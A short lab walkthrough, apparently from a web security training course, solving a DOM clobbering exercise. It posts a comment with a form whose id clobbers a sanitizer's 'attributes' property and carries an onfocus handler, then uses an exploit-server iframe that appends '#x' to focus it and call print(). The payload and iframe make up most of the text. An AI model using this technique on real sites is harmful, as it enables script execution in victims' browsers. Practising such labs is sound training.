1. Go to one of the blog posts and create a comment containing the following HTML:
    
    `<form id=x tabindex=0 onfocus=print()><input id=attributes>`
2. Go to the exploit server and add the following `iframe` to the body:
    
    `<iframe src=https://YOUR-LAB-ID.web-security-academy.net/post?postId=3 onload="setTimeout(()=>this.src=this.src+'#x',500)">`
    
    Remember to change the URL to contain your lab ID and make sure that the `postId` parameter matches the `postId` of the blog post into which you injected the HTML in the previous step.
    
1. Store the exploit and deliver it to the victim. The next time the page loads, the `print()` function is called.